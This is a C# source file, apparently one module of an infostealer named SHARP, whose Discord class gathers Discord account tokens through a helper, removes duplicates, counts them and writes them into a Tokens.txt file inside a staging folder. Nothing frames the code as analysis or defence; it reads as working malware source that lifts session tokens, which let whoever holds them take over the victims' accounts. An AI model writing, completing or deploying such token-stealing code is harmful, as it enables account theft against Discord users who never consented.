using System.Collections.Generic;
using System.IO;
using System.Text;
using System.Threading.Tasks;

namespace SHARP
{
    class Discord
    {
        public static async Task Run(string h)
        {
            List<string> ts = new List<string>();
            var tokens = await dst.GetAccounts();

            StringBuilder sb = new StringBuilder();
            foreach (var token in tokens) 
            {
                if (!ts.Contains(token.Token))
                {
                    Counting.ds++;
                    sb.AppendLine(
                        $"============DISCORD TOKEN============" +
                        $"\n" +
                        $"\nToken: {token.Token}" +
                        $"\r\n");
                    ts.Add(token.Token);
                }
            }

            if (sb.Length > 0)
            {
                Directory.CreateDirectory(h + "\\Discord");
            }

            string filePath = Path.Combine(h, "Discord", "Tokens.txt");

            File.WriteAllText(filePath, sb.ToString());
        }
    }
}
